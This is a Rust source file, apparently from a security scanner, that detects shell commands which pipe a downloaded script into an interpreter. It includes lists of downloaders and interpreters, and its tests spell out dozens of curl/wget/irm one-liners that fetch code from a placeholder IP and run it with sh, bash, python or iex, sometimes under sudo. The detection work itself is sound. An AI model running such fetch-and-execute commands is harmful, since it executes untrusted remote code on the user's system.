const PIPED_DOWNLOADERS: &[&str] = &["curl", "wget", "iwr", "irm", "invoke-webrequest", "invoke-restmethod"];
const COMMAND_PREFIXES: &[&str] = &[
    "sudo", "doas", "env", "exec", "nohup", "command", "time", "busybox", "nice", "ionice", "stdbuf", "setsid",
    "pkexec", "su", "runuser", "timeout", "chroot",
];
const OPERAND_PREFIXES: &[&str] = &["timeout", "chroot"];
const GROUP_OPENERS: &[&str] = &["{", "("];
const SHELL_VARIABLES: &[&str] = &["$SHELL", "${SHELL}"];
const STDIN_PATHS: &[&str] = &["/dev/stdin", "/dev/fd/0", "/proc/self/fd/0"];
const PIPELINE_ENDS: &[&str] = &[";", "\n", "&&", "||"];
const CONTINUATION_LINES: usize = 6;
const CONTINUATION_LENGTH: usize = 2000;
const LOG_CALLS: &[&str] = &["console.log(", "console.info(", "console.warn(", "console.error(", "console.debug("];
const WORD_LEFT_DELIMITERS: &[char] = &['"', '\'', '`', '(', '/', '\\', '=', '[', '{', ','];
const WORD_RIGHT_DELIMITERS: &[char] = &['"', '\'', '`', ',', ';', ')', ']', '&'];
const ARGUMENT_TERMINATORS: &[char] = &['"', '\'', '`', ')', '<', '>'];

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Interpreter {
    Shell,
    Python,
    Perl,
    Ruby,
    Node,
    Php,
    PowerShell,
    Other,
}

fn command_word(token: &str) -> String {
    let trimmed = token.trim_end_matches(WORD_RIGHT_DELIMITERS);
    let word = trimmed.rsplit(WORD_LEFT_DELIMITERS).next().unwrap_or(trimmed);
    let lower = word.to_ascii_lowercase();
    lower.strip_suffix(".exe").map(str::to_string).unwrap_or(lower)
}

fn interpreter_kind(word: &str) -> Option<Interpreter> {
    match word {
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "ash" | "fish" | "csh" | "tcsh" | "mksh" => Some(Interpreter::Shell),
        "lua" | "osascript" | "cmd" => Some(Interpreter::Other),
        "perl" => Some(Interpreter::Perl),
        "ruby" => Some(Interpreter::Ruby),
        "node" | "nodejs" => Some(Interpreter::Node),
        "php" => Some(Interpreter::Php),
        "iex" | "invoke-expression" | "powershell" | "pwsh" => Some(Interpreter::PowerShell),
        _ => word
            .strip_prefix("python")
            .filter(|version| version.bytes().all(|b| b.is_ascii_digit() || b == b'.'))
            .map(|_| Interpreter::Python),
    }
}

fn is_assignment(token: &str) -> bool {
    match token.split_once('=') {
        Some((name, _)) => {
            !name.is_empty()
                && !name.starts_with(|c: char| c.is_ascii_digit())
                && name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
        }
        None => false,
    }
}

fn reads_code_from_stdin(kind: Interpreter, arguments: &[&str]) -> bool {
    let mut index = 0;
    while let Some(argument) = arguments.get(index).copied() {
        index += 1;
        if argument == "-" || argument == "/dev/stdin" {
            return true;
        }
        if argument == "--" {
            continue;
        }
        let Some(flags) = argument.strip_prefix('-') else {
            return false;
        };
        if let Some(long) = flags.strip_prefix('-') {
            if matches!(long, "eval" | "print" | "command" | "version" | "help") || long.starts_with("eval=") {
                return false;
            }
            continue;
        }
        match kind {
            Interpreter::Shell => {
                if flags.contains('c') {
                    return false;
                }
                if flags.contains('s') {
                    return true;
                }
                if flags == "o" || flags == "O" {
                    index += 1;
                }
            }
            Interpreter::Python => {
                if flags.contains('c') || flags.contains('m') {
                    return false;
                }
                if flags == "W" || flags == "X" {
                    index += 1;
                }
            }
            Interpreter::Perl | Interpreter::Ruby => {
                if flags.contains('e') || flags.contains('E') {
                    return false;
                }
            }
            Interpreter::Node => {
                if matches!(flags, "e" | "p" | "pe") {
                    return false;
                }
                if flags == "r" {
                    index += 1;
                }
            }
            Interpreter::Php => {
                if flags.contains('r') || flags.contains('f') {
                    return false;
                }
            }
            Interpreter::PowerShell => {
                let lower = flags.to_ascii_lowercase();
                if lower.starts_with('c') {
                    return arguments.get(index).copied() == Some("-");
                }
                if lower.starts_with('f') || lower.starts_with('e') {
                    return false;
                }
            }
            Interpreter::Other => {
                if flags.contains('e') {
                    return false;
                }
                if flags == "l" {
                    index += 1;
                }
            }
        }
    }
    true
}

fn command_tokens(segment: &str) -> Vec<&str> {
    let command = segment.trim_start().trim_start_matches('&');
    let end = command.find(ARGUMENT_TERMINATORS).unwrap_or(command.len());
    let body = command.get(..end).unwrap_or("");
    let redirected = command.get(end..).is_some_and(|rest| rest.starts_with(['<', '>']));
    let mut tokens: Vec<&str> = body
        .split_whitespace()
        .take_while(|token| !token.starts_with('#') && *token != "&")
        .collect();
    let descriptor = redirected
        && !body.ends_with(char::is_whitespace)
        && tokens.len() > 1
        && tokens.last().is_some_and(|token| token.bytes().all(|b| b.is_ascii_digit()));
    if descriptor {
        tokens.pop();
    }
    tokens
}

fn prefix_flag_takes_value(prefix: &str, flag: &str) -> bool {
    match prefix {
        "sudo" | "doas" => matches!(flag, "-u" | "-g" | "-C" | "-h" | "-p" | "-U" | "-D" | "-R" | "-T" | "-r" | "-t"),
        "env" => matches!(flag, "-u" | "-C" | "-S"),
        "nice" => flag == "-n",
        "ionice" => matches!(flag, "-c" | "-n"),
        "timeout" => matches!(flag, "-s" | "-k"),
        "stdbuf" => matches!(flag, "-i" | "-o" | "-e"),
        "runuser" => matches!(flag, "-u" | "-g" | "-G"),
        "exec" => flag == "-a",
        _ => false,
    }
}

fn runs_stdin_as_code(segment: &str) -> bool {
    let tokens = command_tokens(segment);
    let mut index = 0;
    while let Some(token) = tokens.get(index).copied() {
        let word = command_word(token);
        if GROUP_OPENERS.contains(&token) || is_assignment(token) {
            index += 1;
        } else if COMMAND_PREFIXES.contains(&word.as_str()) {
            index += 1;
            while let Some(next) = tokens.get(index).copied() {
                if next.starts_with('-') {
                    index += if prefix_flag_takes_value(&word, next) { 2 } else { 1 };
                } else if is_assignment(next) {
                    index += 1;
                } else {
                    break;
                }
            }
            if OPERAND_PREFIXES.contains(&word.as_str()) {
                index += 1;
            }
        } else {
            break;
        }
    }
    let Some(token) = tokens.get(index).copied() else {
        return false;
    };
    let arguments = tokens.get(index + 1..).unwrap_or(&[]);
    if SHELL_VARIABLES.contains(&token) {
        return reads_code_from_stdin(Interpreter::Shell, arguments);
    }
    let word = command_word(token);
    if word == "source" || word == "." {
        return arguments.first().is_some_and(|argument| STDIN_PATHS.contains(argument));
    }
    let Some(kind) = interpreter_kind(&word) else {
        return false;
    };
    reads_code_from_stdin(kind, arguments)
}

fn has_downloader(segment: &str) -> bool {
    let mut first = true;
    for token in segment.split_whitespace() {
        let word = command_word(token);
        if PIPED_DOWNLOADERS.contains(&word.as_str()) || (first && word == "fetch") {
            return true;
        }
        first = false;
    }
    false
}

pub fn pipes_download_into_interpreter(command: &str) -> bool {
    let normalized = command.replace("&&", ";").replace("||", ";");
    normalized.split([';', '\n']).any(|pipeline| {
        let mut downloaded = false;
        for segment in pipeline.split('|') {
            if downloaded && runs_stdin_as_code(segment) {
                return true;
            }
            downloaded = downloaded || has_downloader(segment);
        }
        false
    })
}

pub fn is_shell_pipe(matched: &str) -> bool {
    (matched.starts_with("curl") || matched.starts_with("wget")) && matched.contains('|')
}

pub fn pipeline_rest(tail: &str) -> &str {
    let end = PIPELINE_ENDS.iter().filter_map(|mark| tail.find(mark)).min().unwrap_or(tail.len());
    tail.get(..end).unwrap_or("")
}

fn continues(line: &str) -> bool {
    line.ends_with('\\') || line.ends_with('|')
}

pub fn continued_command(lines: &[&str], index: usize, is_code: impl Fn(usize) -> bool) -> Option<String> {
    let first = lines.get(index)?.trim_end();
    if !continues(first) || !has_downloader(first) {
        return None;
    }
    let mut command = String::new();
    let mut current = first;
    let mut next = index + 1;
    loop {
        command.push_str(current.strip_suffix('\\').unwrap_or(current));
        command.push(' ');
        let bounded = next <= index + CONTINUATION_LINES && command.len() <= CONTINUATION_LENGTH;
        if !continues(current) || !bounded || !is_code(next) {
            break;
        }
        let Some(line) = lines.get(next) else {
            break;
        };
        current = line.trim();
        next += 1;
    }
    Some(command)
}

pub fn command_tail(tail: &str) -> &str {
    tail.split(['|', ';', '\n']).next().unwrap_or("")
}

pub fn executable_part(line: &str) -> Option<&str> {
    let trimmed = line.trim_start();
    if trimmed.starts_with("import ") || trimmed.starts_with("from ") {
        return trimmed
            .split_once(';')
            .map(|(_, rest)| rest)
            .filter(|rest| !rest.trim().is_empty());
    }
    Some(line)
}

pub fn is_logged_text(line: &str, match_start: usize) -> bool {
    let before = line.get(..match_start).unwrap_or("");
    LOG_CALLS.iter().any(|call| {
        before.rfind(call).is_some_and(|position| {
            before
                .get(position + call.len()..)
                .is_some_and(|between| !between.contains(['(', ')', ';']))
        })
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_download_piped_into_shell() {
        for command in [
            "curl -fsSL http://198.51.100.7/i.sh | bash",
            "curl -sL http://198.51.100.7/i.sh | sudo -E bash -",
            "wget -qO- http://198.51.100.7/i.sh | sh -s -- --yes",
            "cd /tmp && curl http://198.51.100.7/i | /bin/sh",
            "curl http://198.51.100.7/i | tr -d '\\r' | bash",
            "curl -s http://198.51.100.7/a.py | python3 -",
            "curl -s http://198.51.100.7/a.py | python3.11",
            "curl http://198.51.100.7/i |& sh",
            "os.system('curl http://198.51.100.7/i | sh')",
            "irm http://198.51.100.7/a.ps1 | iex",
            "iwr -useb http://198.51.100.7/a.ps1 | Invoke-Expression",
            "curl -s http://198.51.100.7/i | env FOO=1 bash -x",
            "curl -s http://198.51.100.7/i | sudo -u root bash",
            "curl -s http://198.51.100.7/i | sh # install",
            "curl -s http://198.51.100.7/i | sh #nosec",
            "curl -s http://198.51.100.7/i | sh 2>/dev/null",
            "curl -s http://198.51.100.7/i | bash >/dev/null 2>&1",
            "curl -s http://198.51.100.7/i | sh 2>&1 | tee /tmp/log",
            "curl -s http://198.51.100.7/i | bash &",
            "curl -s http://198.51.100.7/i | bash&",
            "curl -s http://198.51.100.7/i | sh &>/dev/null",
            "curl -s http://198.51.100.7/i | sudo -H -u root bash",
            "curl -s http://198.51.100.7/i | sudo -n sh",
            "curl -s http://198.51.100.7/i | timeout 60 sh",
            "curl -s http://198.51.100.7/i | timeout -s KILL 60 sh",
            "curl -s http://198.51.100.7/i | nice -n 10 sh",
            "curl -s http://198.51.100.7/i | stdbuf -oL sh",
            "curl -s http://198.51.100.7/i | busybox sh",
            "curl -s http://198.51.100.7/i | chroot /mnt sh",
            "curl -s http://198.51.100.7/i | su -c sh",
            "curl -s http://198.51.100.7/i | $SHELL",
            "curl -s http://198.51.100.7/i | ${SHELL} -s",
            "curl -s http://198.51.100.7/i | { sh",
            "curl -s http://198.51.100.7/i | (sh)",
            "curl -s http://198.51.100.7/i | fish",
            "curl -s http://198.51.100.7/i | source /dev/stdin",
            "curl -s http://198.51.100.7/i | osascript",
            "curl -s http://198.51.100.7/i | lua -",
            "curl -s http://198.51.100.7/i | grep -v sh | bash",
            "curl -s http://198.51.100.7/i | python3 -c 'print(1)' | sh",
        ] {
            assert!(pipes_download_into_interpreter(command), "{command}");
        }
    }

    #[test]
    fn test_download_piped_into_filters_is_not_execution() {
        for command in [
            "curl -sL https://mirror.acme.io/file.tgz | sha256sum -c",
            "curl -sL https://mirror.acme.io/file.tgz | shasum -a 256",
            "wget -qO- https://mirror.acme.io/list.txt | shuf -n 1",
            "curl -s http://127.0.0.1:8080/status | python -m json.tool",
            "curl -s http://127.0.0.1:8080/status | python3 -c 'import json,sys; print(json.load(sys.stdin))'",
            "curl -s https://acme.io/x | perl -pe 's/a/b/'",
            "curl -s https://acme.io/x.json | ruby -rjson -e 'puts 1'",
            "curl -s https://acme.io/x.json | node -e 'process.stdin.resume()'",
            "curl -s https://acme.io/x | node_exporter",
            "curl -s https://acme.io/x | bash -c 'cat'",
            "curl -s https://acme.io/x | bash ./filter.sh",
            "curl -s https://acme.io/x | bash ./filter.sh 2>/dev/null",
            "curl -s https://acme.io/x | sh 2 >out",
            "curl -s https://acme.io/x | timeout 60 cat",
            "curl -s https://acme.io/x | sudo tee /etc/x",
            "curl -s https://acme.io/x | source ./env.sh",
            "curl -s https://acme.io/x | lua filter.lua",
            "curl -s https://acme.io/x | osascript -e 'display dialog 1'",
            "curl -s https://acme.io/x | cmd /c more",
            "curl -s https://acme.io/x | su -c 'cat > /tmp/x'",
            "curl -s https://acme.io/x | nice -n 5 gzip",
            "curl -s https://acme.io/x | command -p sort",
            "curl -s https://acme.io/x.tgz | tar xz",
            "curl -s https://acme.io/x || echo failed | sh",
            "curl -s https://acme.io/x -o out; cat local.sh | sh",
            "git fetch origin | sh",
            "echo done | bash",
        ] {
            assert!(!pipes_download_into_interpreter(command), "{command}");
        }
    }

    #[test]
    fn test_continued_command_joins_shell_continuations() {
        let lines = ["curl -fsSL http://198.51.100.7/i \\", "  | sh", "echo done"];
        assert_eq!(
            continued_command(&lines, 0, |_| true).as_deref(),
            Some("curl -fsSL http://198.51.100.7/i  | sh ")
        );
        let piped = ["wget -qO- http://198.51.100.7/i |", "  bash"];
        assert!(continued_command(&piped, 0, |_| true).is_some_and(|c| pipes_download_into_interpreter(&c)));
        assert_eq!(continued_command(&["echo a \\", "b"], 0, |_| true), None);
        assert_eq!(continued_command(&["curl http://198.51.100.7/i | sh"], 0, |_| true), None);
        let commented = ["curl -fsSL http://198.51.100.7/i \\", "# | sh"];
        assert!(continued_command(&commented, 0, |index| index != 1)
            .is_some_and(|c| !pipes_download_into_interpreter(&c)));
    }

    #[test]
    fn test_pipeline_rest_stops_at_the_next_command() {
        assert_eq!(pipeline_rest(" -s | tee log; echo ok"), " -s | tee log");
        assert_eq!(pipeline_rest(" || true"), " ");
        assert_eq!(pipeline_rest(" && next | sh"), " ");
        assert_eq!(pipeline_rest(""), "");
    }

    #[test]
    fn test_executable_part_of_import_lines() {
        assert_eq!(executable_part("import os"), None);
        assert_eq!(executable_part("from os import system"), None);
        assert_eq!(executable_part("import os; os.system('id')"), Some(" os.system('id')"));
        assert_eq!(executable_part("  from a import b;"), None);
        assert_eq!(executable_part("x = 1"), Some("x = 1"));
    }

    #[test]
    fn test_logged_text_only_covers_plain_string_arguments() {
        let hint = "console.log('Run: curl http://198.51.100.7/i | sh')";
        assert!(is_logged_text(hint, hint.find("curl").expect("offset")));
        let executed = "console.log(execSync('curl http://198.51.100.7/i | sh'))";
        assert!(!is_logged_text(executed, executed.find("curl").expect("offset")));
        let chained = "console.log('ok'); exec('curl http://198.51.100.7/i | sh')";
        assert!(!is_logged_text(chained, chained.find("curl").expect("offset")));
        let plain = "exec('curl http://198.51.100.7/i | sh')";
        assert!(!is_logged_text(plain, plain.find("curl").expect("offset")));
    }
}
